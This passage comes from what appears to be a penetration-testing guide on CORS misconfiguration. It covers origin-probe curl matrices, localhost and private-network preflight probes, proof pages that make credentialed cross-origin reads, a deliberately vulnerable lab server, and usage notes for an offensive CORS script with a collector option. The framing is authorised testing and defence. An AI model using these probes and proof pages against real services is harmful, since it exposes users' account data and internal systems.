1. Enumerate subdomains from the engagement's authorised sources: DNS records, certificate transparency logs, the application's own links and configuration.
2. Probe the API with a sample of real subdomain origins and with a non-existent one (`https://nonexistent-probe.example.com`). If a non-existent subdomain is trusted, the matcher is wildcard-subdomain logic and any *future* or *claimable* subdomain is trusted too.
3. For each trusted real subdomain, assess its own posture at the level the scope permits: does it reflect user input (an XSS there becomes a credentialed API read here), does it host user content, is it a third-party service on a CNAME, is its TLS and patching current?
4. Check for dangling CNAMEs among trusted subdomains — a subdomain takeover on a trusted host is a complete CORS bypass with no flaw in the API at all.
5. Report the trust, the weakest demonstrated link, and the proven read from a test subdomain if the engagement provides one. If no trusted subdomain could be shown attacker-reachable, report overreach as a hardening finding with the reasoning explicit, not as a proven critical.

```bash
# Does the matcher trust arbitrary subdomains, including ones that do not exist?
curl -s -i https://api.example.com/v1/account \
  -H "Origin: https://nonexistent-probe-7f3a.example.com" \
  -H "Cookie: session=TESTSESSION" | grep -i "access-control"

# And a real, low-trust sibling — the blog, the docs host, the vendor portal
curl -s -i https://api.example.com/v1/account \
  -H "Origin: https://blog.example.com" \
  -H "Cookie: session=TESTSESSION" | grep -i "access-control"
```

## Deep dive: HTTP origins trusted by HTTPS applications

An HTTPS application that includes the `http://` spelling of any origin in its allowlist has quietly downgraded its own boundary. An attacker who can influence any plain-HTTP page on that host — through a network position on the victim's path, an HTTP-only legacy page, an open redirector served over HTTP, or injected content on an insecure sibling — obtains script execution in an origin the API trusts with credentialed reads. Even where the trusted HTTP origin is the application's own host, the trust says: "whoever can speak for the insecure version of us may read the secure application's data."

The browser nuance the tester must state correctly: a secure page cannot be framed or redirected into existence on the HTTP origin by CORS alone, and modern browsers upgrade or block much mixed content. The realistic attacker positions are a network attacker on the victim's local network or upstream path serving content for the HTTP origin, and any pre-existing attacker-influenced content on that origin. That is a narrower precondition than reflection — and a completely standard one in threat models that include hostile Wi-Fi and compromised routers, which is most of them.

Probes:

```bash
# HTTP spelling of the application's own origin
curl -s -i https://api.example.com/v1/account \
  -H "Origin: http://app.example.com" \
  -H "Cookie: session=TESTSESSION" | grep -i "access-control"

# HTTP spelling of every trusted subdomain found in Phase 1
curl -s -i https://api.example.com/v1/account \
  -H "Origin: http://blog.example.com" \
  -H "Cookie: session=TESTSESSION" | grep -i "access-control"
```

The fix is never "also block HTTP at the API" alone; it is removing HTTP origins from the allowlist, serving HSTS on the trusted hosts, and eliminating the HTTP content that made the origin usable — see the Defence notes.

## Deep dive: Preflight-free exploitation via simple requests

Defenders often validate a CORS fix by testing a `fetch` with a JSON content type, watching the preflight fail, and declaring the issue closed. The simple-request rules say otherwise. Any read of a `GET` endpoint needs no preflight ever, and many write-shaped or data-returning `POST` endpoints can be reached with `application/x-www-form-urlencoded`, `multipart/form-data`, or `text/plain` bodies. If the server's CORS response headers authorise the attacker's origin, the response to that simple request is fully readable — the absence of a preflight removed a checkpoint, not the vulnerability.

The exploitation shapes to test, in order:

1. Credentialed `GET` read. The baseline case; no preflight exists for `GET` in any configuration.
2. `POST` with `text/plain` body carrying JSON, against APIs that parse by body content rather than declared type. The request is simple; frameworks that bind JSON regardless of content type process it fully.
3. `POST` with form encoding against APIs that accept both form and JSON bindings for the same route — common in frameworks with multiple body parsers mounted globally.
4. Requests whose only non-simple element is a header the server reflects in `Access-Control-Allow-Headers` during preflight — test whether the preflight is actually stricter than the marketing; if the preflight authorises the attacker's origin anyway, the "preflight protection" is illusory.

```javascript
// Simple-request read: no preflight is triggered by this shape.
fetch('https://api.example.com/v1/account', {
  method: 'POST',
  credentials: 'include',
  headers: { 'Content-Type': 'text/plain' },
  body: JSON.stringify({ query: 'account' })
})
  .then(r => r.text())
  .then(t => console.log('read:', t))
  .catch(e => console.log('blocked:', e));
```

For the report, name which requests in the proof were simple and which required a preflight, and whether the preflight decision or the actual-response decision was the permissive one. Fixes that tighten only the preflight leave simple-request reads fully open, and the retest must include a simple-request proof to catch exactly that regression.

## Deep dive: CORS on internal, intranet, and localhost services

The victim's browser sits inside the network perimeter. It can resolve internal names, reach RFC1918 addresses, and connect to services bound to `localhost` — developer servers, admin agents, router interfaces, local sync tools, container dashboards — that no external attacker can touch directly. When such a service answers cross-origin requests permissively, a public website becomes a remote console for the victim's internal network. This is the CORS face of the broader private-network problem that the Private Network Access specification work addresses by progressively restricting public-to-private requests; at the time of writing, enforcement is partial and browser-dependent, so the service's own CORS and authentication posture remains the operative control in most real networks.

Why internal services fail this test so reliably:

- They were built assuming "only local users can reach this," so they ship permissive or reflected CORS to make local development convenient — the classic case is a development server or local agent reflecting any origin so any local web app can integrate during development, left enabled in the shipped product.
- They authenticate by network position or not at all, so a credentialed read needs no cookie: the browser's location *is* the credential, and CORS reflection hands the read to any website.
- They expose state-changing and data-returning endpoints on the same permissive policy, so a public page can both read internal data and, via simple requests, trigger internal actions — the action half being CSRF against a target that cannot be reached any other way.

Testing, only where scope explicitly includes it:

```bash
# From the tester's own machine this proves nothing about the victim's network.
# The meaningful test runs in a browser on a machine inside the target network,
# or against a lab replica of the service. Header probes against a lab instance:
curl -s -i http://127.0.0.1:2375/version \
  -H "Origin: https://attacker.example" | grep -i "access-control"

curl -s -i http://127.0.0.1:8080/api/status \
  -H "Origin: null" | grep -i "access-control"
```

(The two examples use a container daemon port and a generic local admin port as shapes; substitute the in-scope service's real address, and never probe a third party's machine.)

The browser proof for internal services loads the tester origin page in a browser on an in-scope internal machine and records what it could read from the internal endpoint. Report the network precondition plainly — "any website visited by any user on the office network" is the impact statement — and treat DNS-rebinding-adjacent reasoning as out of this skill's scope unless the engagement names it; the CORS claim stands on the service's own headers.

## Deep dive: Response caching of CORS headers

CORS headers are response headers, and responses get cached — by CDNs, by shared proxies, and by the browser's own preflight cache. Two distinct failures follow.

The first is the missing `Vary: Origin`. When an endpoint's `Access-Control-Allow-Origin` depends on the request's `Origin` but the response omits `Vary: Origin`, a shared cache may store the response generated for one origin and serve it — headers included — to requests from another. The consequences run in both directions:

- Availability and integrity confusion: a response cached with the legitimate origin's CORS headers is served to the attacker's origin, or vice versa, making test results irreproducible and production behaviour dependent on cache state. Testers must consider cache state whenever probe results are inconsistent between runs.
- Exploitable leakage: if a response cached for a trusted origin — including a credentialed, personalised body in the worst misconfigurations where caches key poorly — is served cross-origin under conditions the browser accepts, the cache has manufactured a CORS bypass the application code never wrote. The realistic, commonly observed version is header-level: cached permissive headers attached to responses that should not carry them.

The test, using unique test URLs so no real user's cache entry is touched:

```bash
URL="https://api.example.com/v1/account?cacheprobe=tester-7f3a"

# Prime with a trusted origin
curl -s -i "$URL" -H "Origin: https://app.example.com" \
  -H "Cookie: session=TESTSESSION" | grep -i "access-control\|vary\|age\|x-cache"

# Immediately re-request with an attacker origin and with no origin;
# permissive headers persisting across these requests indicate shared caching
curl -s -i "$URL" -H "Origin: https://attacker.example" | grep -i "access-control\|age\|x-cache"
curl -s -i "$URL" | grep -i "access-control\|age\|x-cache"
```

Cache headers (`Age`, CDN-specific hit markers) corroborate that a stored response was served. Any indication that personalised, credentialed responses are shared-cacheable at all is a separate, serious finding to escalate beyond this skill.

The second failure is the preflight cache: `Access-Control-Max-Age` values of hours or days mean a permissive preflight decision persists in every visitor's browser long after the server is fixed. During retests, use a fresh browser profile, or the cached preflight will make a fixed server look still-vulnerable — and during incident response, the max-age value is the honest answer to "how long will browsers keep honouring the old policy for this origin and URL."

## The CORS / CSRF boundary

Confusing these two is the most common professional error in this area, so the boundary is stated as a decision procedure:

- Can the attacker's script *read the response* to a credentialed cross-origin request? That requires CORS permission. If the read succeeds because of a header flaw, it is a CORS finding under this skill (CWE-942).
- Can the attacker's page *cause* a credentialed cross-origin request whose *effect* harms the victim, without reading anything? That requires only the absence of CSRF defences. It is a CSRF finding (CWE-352), tested with the CSRF methodology, regardless of what CORS headers say — indeed a strict CORS policy does not prevent simple-request CSRF at all.
- Both at once is common and is reported as two findings with a shared proof narrative: the simple request changes state (CSRF), and its sensitive response is readable (CORS). Each half has a different fix — tokens and `SameSite` discipline for the first, allowlist discipline for the second — which is why they must not be merged.
- `SameSite` cookies cut across both: `SameSite=Lax` or `Strict` session cookies are withheld from cross-site subresource and `fetch` contexts in modern browsers, which can block a CORS proof that relies on cookie credentials from a cross-*site* (though not cross-*origin*, same-site) attacker page. Record the cookie attributes and the site relationship of the proof origin; a proof blocked only by `SameSite` is a defence-in-depth observation about the CORS headers, with the residual risk stated — not a proven read, and not nothing.

## Exploitation proof: the complete credentialed read

The proof below is the standard of evidence for this skill. Host it on the tester-controlled origin, open it in a browser logged in as the test account, and record the output. It demonstrates the full chain — credentialed cross-origin read of a sensitive endpoint — and nothing beyond it: it displays the test account's own data to the tester.

```html
<!DOCTYPE html>
<html>
<head><meta charset="utf-8"><title>CORS proof — tester origin</title></head>
<body>
<h1>CORS credentialed-read proof</h1>
<pre id="out">running…</pre>
<script>
  const target = 'https://api.example.com/v1/account';
  const out = document.getElementById('out');
  fetch(target, { credentials: 'include' })
    .then(async r => {
      const body = await r.text();
      out.textContent =
        'READ SUCCEEDED from origin ' + location.origin + '\n' +
        'status: ' + r.status + '\n' +
        'body (test account data):\n' + body;
    })
    .catch(err => {
      out.textContent =
        'READ BLOCKED from origin ' + location.origin + '\n' + err +
        '\n(The request was sent; the browser withheld the response.)';
    });
</script>
</body>
</html>
```

And the `null`-origin variant, used when the matrix shows `null` is trusted:

```html
<!DOCTYPE html>
<html>
<head><meta charset="utf-8"><title>CORS null-origin proof</title></head>
<body>
<h1>CORS null-origin proof</h1>
<iframe sandbox="allow-scripts" srcdoc="
  <script>
    fetch('https://api.example.com/v1/account', { credentials: 'include' })
      .then(r => r.text())
      .then(t => parent.postMessage(t, '*'))
      .catch(e => parent.postMessage('blocked: ' + e, '*'));
  </script>
"></iframe>
<pre id="out">waiting…</pre>
<script>
  addEventListener('message', e => {
    document.getElementById('out').textContent =
      'sandboxed iframe (Origin: null) read:\n' + e.data;
  });
</script>
</body>
</html>
```

Reading proof results honestly:

- A resolved `fetch` with the test account's body is proof. Screenshot it, save the page source, and save the matching `curl` matrix rows.
- A rejected promise (`TypeError: Failed to fetch` in Chromium-family browsers) means the browser withheld the response — for CORS reasons, a preflight failure, or a network failure. Distinguish them in the browser's developer console, which names CORS blocks explicitly, before writing any conclusion.
- An opaque response (`response.type === 'opaque'` under `no-cors` mode) is not a read and proves nothing about readability; `no-cors` proofs are a common self-deception and are not accepted as evidence under this skill.

## Deep dive: Private Network Access preflights

The internal-services section above has a second gate in Chromium-family
browsers: Private Network Access (PNA). Where CORS decides whether a
cross-origin response may be *read*, PNA additionally restricts requests
from a less-private address space to a more-private one — public page to
RFC1918 host, or public/private page to loopback. The browser sends a
preflight carrying `Access-Control-Request-Private-Network: true` ahead of
such a request, and the target must answer with
`Access-Control-Allow-Private-Network: true` alongside the usual CORS
grant, or the request is not delivered at all. Enforcement has rolled out
in phases and differs by browser and version, which is exactly why the
browser name and version belong in the evidence: a proof that fails only
because PNA intervened is a different result from one that fails on the
origin check, and a service that opts in with the PNA header has made a
deliberate, reviewable decision to be reachable from less-private origins.

Tester procedure, against an in-scope internal or lab service only:

```bash
# 1. Does the service opt in to private-network access from a foreign origin?
curl -s -i -X OPTIONS "http://192.168.1.50:8080/status" \
  -H "Origin: https://attacker.example" \
  -H "Access-Control-Request-Method: GET" \
  -H "Access-Control-Request-Private-Network: true" \
  | grep -i "access-control"

# 2. Control: the same preflight without the PNA request header.
#    A grant in (1) but not (2) — or vice versa — shows the PNA path is
#    handled by different code than the ordinary CORS path.
curl -s -i -X OPTIONS "http://192.168.1.50:8080/status" \
  -H "Origin: https://attacker.example" \
  -H "Access-Control-Request-Method: GET" \
  | grep -i "access-control"

# 3. Trusted-origin control: is the PNA opt-in scoped to a real allowlist,
#    or granted to whoever asks?
curl -s -i -X OPTIONS "http://192.168.1.50:8080/status" \
  -H "Origin: https://app.example.com" \
  -H "Access-Control-Request-Method: GET" \
  -H "Access-Control-Request-Private-Network: true" \
  | grep -i "access-control"
```

Reading the results:

| Observation | Meaning |
|---|---|
| `Allow-Private-Network: true` + reflected foreign origin | The service has opted in to public-origin reachability; combine with the credential analysis before rating |
| PNA grant present, origin grant absent | Request may be delivered but response unreadable cross-origin; still relevant to CSRF-style impact on the internal service |
| No PNA grant | Chromium-family browsers block delivery from less-private origins; other browsers and non-browser clients are unaffected — do not report this as "protected" without the browser qualifier |
| PNA grant only for the trusted origin | The intended shape; verify the trusted origin itself is not attacker-controllable (subdomain takeover, shared hosting) |

Two cautions. First, `curl` proves what the service *says*; only a browser
on a machine in the relevant network position proves what is delivered and
readable, as with every proof in this skill. Second, never probe real
third-party private addresses from a victim-position browser outside the
authorised scope — the internal target list comes from the scope record or
the lab, not from scanning the test network.

## Deep dive: Exposed headers and wildcard lists under credentials

Passing the origin check does not make every response header readable.
Script on a cross-origin page sees only the CORS-safelisted response
headers — `Cache-Control`, `Content-Language`, `Content-Length`,
`Content-Type`, `Expires`, `Last-Modified`, `Pragma` — plus whatever the
actual response names in `Access-Control-Expose-Headers`. `Set-Cookie` is
never readable. This cuts both ways for the tester:

- **Impact measurement.** If a credentialed read succeeds but the sensitive
  values live in headers (tokens, internal IDs, pagination or rate-limit
  state that reveals account standing), check whether those headers are
  exposed; an over-broad expose list is part of the finding's impact, and a
  narrow one bounds it honestly.
- **False negatives.** A proof that reads the body but not the header it
  went looking for has not failed — it has hit the exposure filter. Check
  the raw response in the network panel before concluding anything.

The wildcard behaves differently across the credential boundary, and this
is where configurations copied from tutorials break or over-grant. For
requests *without* credentials, `*` in `Access-Control-Allow-Methods`,
`Access-Control-Allow-Headers`, and `Access-Control-Expose-Headers` acts
as a wildcard. For credentialed requests (`credentials: 'include'`), the
Fetch standard treats `*` in those lists as a literal name — a method,
header, or exposed header literally called `*` — so it grants nothing.
Consequences worth probing explicitly:

| Configuration seen | Credentialed reality | Tester move |
|---|---|---|
| Reflected origin + credentials + `Allow-Headers: *` | Preflight fails for non-safelisted headers such as `Authorization` | Record as a broken-but-not-exploitable configuration; do not claim the header path works |
| Reflected origin + credentials + enumerated `Allow-Headers` echoing the request | Any header the attacker names is permitted | Name a sensitive header in the preflight probe and record the echo |
| `Expose-Headers: *` with credentials | Nothing extra exposed | Bound the impact statement to body + safelisted headers |
| `Expose-Headers` enumerating sensitive headers | Those headers are readable by the granted origin | Include a header-read in the browser proof, not only a body-read |

Probe the preflight echo directly, then confirm in the browser:

```bash
# Does the preflight enumerate, echo, or wildcard the requested headers?
curl -s -i -X OPTIONS "https://api.example.com/v1/account" \
  -H "Origin: https://attacker.example" \
  -H "Access-Control-Request-Method: PUT" \
  -H "Access-Control-Request-Headers: authorization, x-probe-header" \
  | grep -i "access-control"
```

```html
<!-- Header-read proof: run from the tester origin, test account session.
     Lists exactly which response headers script can see. -->
<script>
  fetch('https://api.example.com/v1/account', { credentials: 'include' })
    .then(r => {
      const visible = [...r.headers.keys()].sort();
      document.body.textContent =
        'status ' + r.status + '\nheaders visible to script:\n' +
        visible.join('\n');
    })
    .catch(e => { document.body.textContent = 'blocked: ' + e; });
</script>
```

Compare the script-visible list against the raw response headers in the
network panel. The difference is the exposure filter doing its job; any
sensitive header present in *both* lists, readable from a foreign origin
with credentials, belongs in the finding with the header name quoted.

## Tooling

> [!TIP]
> Capability first: CORS testing needs exactly three capabilities — sending requests with arbitrary `Origin` values and reading raw response headers, intercepting and repeating browser requests, and executing JavaScript from a controlled origin inside a browser that holds a real session. Every tool below serves one of those capabilities; no scanner substitutes for the browser proof.

| Tool | Use in this skill | Discipline |
|---|---|---|
| `curl` | The full origin matrix, preflight probes, cache probes | Save commands and raw header output verbatim; change one variable per request |
| Browser developer console / network panel | The exploitation proof; distinguishing CORS blocks from network errors; reading the browser's own CORS error messages | Run proofs only from the tester-controlled origin, in a profile holding the test account's session |
| Burp Suite | Intercepting the application's real cross-origin traffic; Repeater for matrix iteration; comparing responses across origins | Hold the session and request constant; vary only the `Origin` or preflight headers per iteration |
| A static page host on a tester-controlled origin | Hosting the proof pages, including the sandboxed-iframe `null` proof | The origin must be one the tester fully controls; record its exact scheme, host, and port in the evidence |
| Local lab replica | Internal-service and localhost testing without touching third-party machines | Mirror the service version and configuration; label lab results as lab results |

Tooling notes:

- `curl` never proves exploitability. It proves what the server *says*; only the browser proves what the browser *does* with it — credentialed wildcard rejection, preflight caching, and `SameSite` behaviour are all browser-side and invisible to `curl`.
- The browser console is a primary source: its CORS messages state which check failed ("does not have HTTP ok status" for a failed preflight, a missing or mismatched `Access-Control-Allow-Origin` for a blocked read). Quote the message in the evidence instead of paraphrasing it.
- When iterating the matrix in Burp Repeater, keep one tab per origin value with the tab labelled by that value; CORS evidence collapses into mush when the origin that produced a response is recorded from memory.
- Record browser name and version for every proof. CORS and Private Network Access enforcement evolve between releases, and a result that cannot be tied to a browser version cannot be retested meaningfully.
- Avoid automated CORS scanners as anything but a lead generator: they reliably find reflection and reliably misjudge everything else — wildcards with bearer tokens, `SameSite`-limited proofs, and allowlists whose flaw is a regex edge they never send.

## Evidence & reporting

Use the Evidence -> Finding -> Path format for every result.

Evidence: the raw, reproducible artifacts.

- The scope record and the test accounts used, with the session's cookie attributes (`SameSite`, `Secure`, `HttpOnly`) noted because they bound the proof.
- The baseline trio: no origin, legitimate origin, foreign origin — full request and response headers for each.
- The complete origin matrix: every origin value sent, the full CORS response headers returned, and a hit/miss verdict per row.
- Preflight probes and responses for every non-simple method and header combination the proof relies on, including `Access-Control-Max-Age`.
- The browser proof: the proof page source, the tester origin it ran on, the browser and version, the console output, and a screenshot or log of the data read — test account data only.
- The negative control: the same proof failing where it should fail (credentials omitted, or a correctly configured endpoint), with the browser's blocking message quoted.
- Cache-probe results where caching was tested: the priming and follow-up responses with `Age` and cache-status headers.

Finding: the interpreted result, written once per flawed CORS policy — usually once per application or middleware, with affected endpoints listed, not once per endpoint.

- Title naming the mechanism, for example: Credentialed CORS origin reflection on the account API; or: API trusts the `null` origin with credentials.
- Location: the endpoints and route families sharing the policy, the implementing layer if known (middleware, proxy, per-route code), and the authentication context.
- The allowlist behaviour as inferred from the matrix, stated as a rule: "reflects any origin," "trusts any subdomain of example.com," "accepts origins containing example.com as a substring," with the matrix rows that establish it.
- Proven impact first: the exact data the proof read, from which origin, under which credential mode. Then clearly labelled plausible impact: data sensitivity across the affected endpoints, the population of victims, and preconditions such as a trusted-subdomain compromise.
- Browser factors stated explicitly: whether `SameSite` limited the proof, whether the proof needed a preflight, and which browsers/versions the proof was observed in.
- Severity rationale tied to data sensitivity and trust breadth — reflection to the whole web, `null` trust, subdomain trust, and single-registrable-domain regex flaws are not the same severity and must not be reported as if they were.
- Remediation summary pointing to the Defence notes.

Path: the attack path and the remediation path.

- Entry point and prerequisites: a victim visiting any attacker page (reflection, `null`), a victim visiting a page while an attacker holds a trusted-subdomain position, or a user on an internal network visiting a public page (internal services).
- Steps at a high level: victim's browser sends the credentialed request from the trusted-by-policy origin, the server authorises the read, the script exfiltrates the response to the attacker's infrastructure. No weaponised runbook against real users is included or needed.
- Blast radius: every endpoint sharing the policy, every origin class the matcher trusts, and every user population whose browser will honour it.
- Fix path: the allowlist change required, the sibling matchers and layers to audit (proxy and application must agree), the cache and max-age consequences, and the retest matrix that will prove the fix.
- Retest record: date, tester, browser, the original matrix replayed in full, the proof and control results, and pass or fail per row.

Redaction rules: remove session tokens and any real personal data from evidence copies; test-account data shown in proofs should itself be synthetic where the engagement permits creating it.

## Defence notes

For developers and for validating fixes:

- Use an exact allowlist of full serialised origins. Compare the request's `Origin` value, as a complete string, against a server-side list of exact origins — scheme, host, and port included. This is the control the OWASP guidance and the Fetch Standard's model both assume, and every flaw class in this skill is a departure from it.
- Never reflect. Echoing the request's `Origin` into `Access-Control-Allow-Origin` is trust granted to whoever asks; there is no configuration of reflection that is safe for credentialed, sensitive responses.
- Never allowlist `null`. Opaque origins are attacker-mintable by design. If a legitimate component sends `Origin: null`, fix the component's origin story — serve it from a real origin — rather than trusting the value.
- Treat subdomain trust as a security decision, not a convenience. If subdomains must be trusted, enumerate them exactly. A wildcard-subdomain rule makes the weakest host on the domain — including third-party services on CNAMEs and any future subdomain — a trusted reader of the API.
- Do not trust HTTP origins from an HTTPS application. Remove `http://` entries, deploy HSTS on trusted hosts, and eliminate the insecure content that made the HTTP origin reachable.
- Set `Access-Control-Allow-Credentials: true` only where credentialed reads are genuinely required, and audit that set regularly; endpoints that do not need it should not send it, because it is the header that converts a loose origin policy into a data breach.
- Send `Vary: Origin` on every response whose CORS headers depend on the request's `Origin` — and `Vary: Access-Control-Request-Headers` where preflight responses depend on requested headers — so shared caches can never serve one origin's policy to another.
- Keep credentialed responses out of shared caches entirely: correct cache headers for authenticated content are a precondition for any CORS policy to mean what it says.
- Prefer not needing CORS breadth at all: same-origin proxying through the application's own origin, or a single well-defined API origin, removes whole classes of matching logic. Architecture that avoids the allowlist beats a perfectly maintained allowlist.
- Write matchers as comparisons, not patterns. If a regular expression is unavoidable, anchor it (`^` and `$`), escape every dot, build it from the exact allowlist entries rather than from a domain suffix, and unit-test it against the attack matrix in this skill: reflection, `null`, prefix, suffix, substring, unescaped-dot, scheme-downgrade, and port variants must all fail.
- Apply one policy in one place. Divergent CORS logic across a CDN, a proxy, and the application guarantees a route where the loosest layer wins; consolidate, and test the consolidated result at the edge the browser actually talks to.
- Set a conservative `Access-Control-Max-Age`. Long preflight caches delay both attacks' discovery and fixes' effect; minutes, not days, for credentialed APIs.
- Remember what CORS is not: it is not authentication, not authorisation, and not CSRF defence. Endpoints still need full server-side access control on every request, because non-browser clients ignore CORS entirely — CWE-639-style authorisation failures are untouched by any header in this skill.
- Add regression tests: the probe matrix, stored as automated tests against staging, must show the legitimate origins working and every attack origin refused after any change to CORS code or configuration.

## Common mistakes

- Reporting `Access-Control-Allow-Origin: *` on a public, unauthenticated response as a vulnerability.
- Reporting reflection without checking whether `Access-Control-Allow-Credentials: true` is present and whether the endpoint returns anything sensitive.
- Claiming a credentialed read from `curl` output alone, without a browser proof — the browser blocks several configurations that look exploitable in raw headers, starting with wildcard-plus-credentials.
- Using `no-cors` mode or an opaque response as "proof" of a read.
- Testing only one foreign origin and missing `null`, subdomain, regex-edge, and scheme variants — the classes real allowlists actually fail on.
- Forgetting the preflight path, or testing only the preflight and missing simple-request reads of `GET` endpoints.
- Ignoring `SameSite` cookie attributes and then either overclaiming (the proof could not have worked cross-site) or underclaiming (dismissing a same-site subdomain-trust finding that `SameSite` does not mitigate).
- Missing a missing `Vary: Origin` because probes were run once each; cache effects need repeated, ordered probes.
- Testing only success responses and missing different CORS behaviour on error, redirect, or unauthenticated responses.
- Treating CORS as the fix for CSRF, or reporting a state-changing simple request as a CORS finding when nothing was read.
- Assuming a framework default is safe without probing it; defaults differ across versions and across development/production modes, and development-mode origin reflection ships to production regularly.
- Retesting a fix with only the originally reported origin value, while the flawed matcher still accepts five other attack shapes.
- Probing internal or localhost services from the tester's own external machine and reporting the inevitable non-result as "not vulnerable" — the test is only meaningful from a browser inside the network.


## Worked walkthrough: reflection vs allowlist in a tester-owned lab

> [!NOTE]
> The lab below is the whole proof discipline in miniature: a benign
> marker response, a foreign test origin, and header evidence. In a
> real engagement the same matrix runs against the scoped target with
> test accounts, and the browser read is demonstrated from a
> tester-controlled origin before anything is called exploitable.

Save as `cors_lab.py` and run it on the test machine. `/vuln`
reflects any `Origin` with credentials allowed; `/fixed` answers
only the exact allow-listed origin. Both send `Vary: Origin`.

```python
#!/usr/bin/env python3
"""Tester-owned CORS lab: allowlist vs reflection, header evidence only."""
from http.server import BaseHTTPRequestHandler, HTTPServer
ALLOWED = {"https://app.lab.example"}
class H(BaseHTTPRequestHandler):
    def do_GET(self):
        origin = self.headers.get("Origin", "")
        body = b'{"account":"lab-test-user","marker":"MUSE-RED-LAB"}'
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Vary", "Origin")
        if self.path == "/vuln" and origin:
            self.send_header("Access-Control-Allow-Origin", origin)
            self.send_header("Access-Control-Allow-Credentials", "true")
        elif self.path == "/fixed" and origin in ALLOWED:
            self.send_header("Access-Control-Allow-Origin", origin)
            self.send_header("Access-Control-Allow-Credentials", "true")
        self.send_header("Content-Length", str(len(body))); self.end_headers()
        self.wfile.write(body)
    def log_message(self, *a): pass
if __name__ == "__main__":
    HTTPServer(("127.0.0.1", 18081), H).serve_forever()
```

```bash
python3 cors_lab.py &
# Foreign origin against the reflecting endpoint: reflection + credentials
curl -si -H "Origin: https://attacker.lab.example" \
  http://127.0.0.1:18081/vuln | grep -iE "^HTTP|access-control|vary"
# Same origin against the fixed endpoint: no CORS grant at all
curl -si -H "Origin: https://attacker.lab.example" \
  http://127.0.0.1:18081/fixed | grep -iE "^HTTP|access-control|vary"
# Legitimate origin against the fixed endpoint: exact grant, credentials on
curl -si -H "Origin: https://app.lab.example" \
  http://127.0.0.1:18081/fixed | grep -iE "^HTTP|access-control|vary"
kill %1
```

Expected results, verified against this exact code: the first
response carries `Access-Control-Allow-Origin:
https://attacker.lab.example` with `Access-Control-Allow-Credentials:
true` (the critical pattern); the second carries no
`Access-Control-Allow-Origin` header (the browser will block the
read); the third grants only `https://app.lab.example`. Then run the
full origin matrix from the Techniques section against the real
target — `null`, suffix, prefix, substring, unescaped-dot, scheme,
and port variants — because a matcher can pass this walkthrough's
three rows and still fail five others. Record every row's headers;
the matrix, not a single reflected header, is the evidence.

## Self-check

Before closing any CORS work, confirm every item:

- [ ] Target, scope, permission, accounts, attacker origin, and stop conditions were recorded before the first probe.
- [ ] A baseline trio (no origin, legitimate origin, foreign origin) exists for every tested endpoint.
- [ ] The full origin matrix was run authenticated, and every row's verdict rests on recorded response headers.
- [ ] Reflection, `null`, subdomain, prefix, suffix, substring, unescaped-dot, scheme, and port variants were each tested or explicitly ruled out.
- [ ] Preflight behaviour was probed separately from actual-request behaviour for the methods and headers in use.
- [ ] Every claimed read was demonstrated in a real browser from a tester-controlled origin, with a negative control.
- [ ] Credential mode, `SameSite` attributes, and browser/version are recorded for each proof.
- [ ] Wildcard results were interpreted under the credentialed-wildcard rule, not reported by slogan.
- [ ] `Vary: Origin` and cache behaviour were tested wherever the policy is dynamic.
- [ ] In-scope internal or localhost services were tested from inside the network, or marked untested with the reason.
- [ ] CORS findings and CSRF findings are separated, each with its own mechanism and fix.
- [ ] Proof stayed at test-account depth; no real user's data was read and no shared cache was poisoned.
- [ ] Evidence follows Evidence -> Finding -> Path, with the matrix and proof artifacts preserved.
- [ ] Remediation names exact allowlisting, `Vary` discipline, and credentials posture explicitly.
- [ ] Retest steps replay the whole matrix, not only the reported origin.

## Sources & references

Primary references consulted for the protocol details and technique classes in this skill. The Fetch Standard is the authority for browser behaviour; the research references are the authority for the exploitation patterns.

- WHATWG — Fetch Standard, CORS protocol and CORS-preflight fetch. The normative definitions of simple requests, preflights, credential modes, and the header checks browsers perform. https://fetch.spec.whatwg.org/
- MDN Web Docs — Cross-Origin Resource Sharing (CORS). The practical reference for `Origin`, `Access-Control-Allow-Origin`, `Access-Control-Allow-Credentials`, preflight mechanics, and credentialed-request rules. https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CORS
- MDN Web Docs — Same-origin policy. The baseline isolation rule that CORS relaxes. https://developer.mozilla.org/en-US/docs/Web/Security/Defenses/Same-origin_policy
- OWASP — HTML5 Security Cheat Sheet, CORS section, and OWASP CORS guidance in the Cheat Sheet Series. Allowlist discipline and the never-reflect rule used in the Defence notes. https://cheatsheetseries.owasp.org/cheatsheets/HTML5_Security_Cheat_Sheet.html
- OWASP Web Security Testing Guide — Testing for CORS (WSTG-CLNT-01 family of client-side tests and CORS misconfiguration testing guidance). https://owasp.org/www-project-web-security-testing-guide/
- PortSwigger Web Security Academy — CORS. Lab-backed treatment of origin reflection, `null` origin trust, and allowlist bypasses. https://portswigger.net/web-security/cors
- James Kettle — "Exploiting CORS misconfigurations for Bitcoins and bounties," PortSwigger Research. The primary research write-up for reflection, `null` trust, and trusted-subdomain exploitation against production systems. https://portswigger.net/research/exploiting-cors-misconfigurations-for-bitcoins-and-bounties
- CWE-942 — Permissive Cross-domain Policy with Untrusted Domains. MITRE. The weakness definition for overly permissive cross-origin trust. https://cwe.mitre.org/data/definitions/942.html
- CWE-639 — Authorization Bypass Through User-Controlled Key. MITRE. Referenced for the boundary between CORS exposure and the underlying authorisation failures CORS never fixes. https://cwe.mitre.org/data/definitions/639.html
- W3C / WHATWG — Private Network Access specification work. Context for public-to-private request restrictions relevant to internal and localhost services. https://wicg.github.io/private-network-access/

---
*Part of Muse-Red by adip (adiprmx) — the original library at github.com/adiprmx/Muse-Red. © 2026 adip, licensed under the Muse-Red License (MRL) v1.0.*

<!-- usage:start -->


## Paket skrip — cara pakai

offensive-cors - misconfiguration detector with working PoC.

**Prasyarat:** Python 3.9+ dan repo ini sudah di-clone. Tidak ada dependensi
eksternal; semua modul memakai stdlib. Skrip berjalan sama di Android (Termux atau
Harness), Linux, macOS dan Windows — shell dan path dipilih otomatis lewat
`mred.sysinfo`.

Berkas alat: `scripts/offensive_cors.py`

### Langkah 1 — cek alatnya ada

```bash
python3 tools/muse-run.py cors --help
```

Sinopsis: `usage: offensive_cors [-h] --url URL [--poc POC] [--collector COLLECTOR] [--timeout TIMEOUT] [--evidence EVIDENCE]`

### Langkah 2 — jalankan dari root repo

```bash
python3 tools/muse-run.py cors --url 'https://target.tld'
```

Tambahkan `--evidence ./evidence` untuk menyimpan bukti JSONL/TSV berstempel
waktu. Semua temuan yang mau masuk laporan harus lewat folder ini.

```bash
python3 tools/muse-run.py cors --evidence ./evidence
```

### Langkah 3 — baca hasilnya

- exit code `0` = alat selesai, bukan berarti target rentan
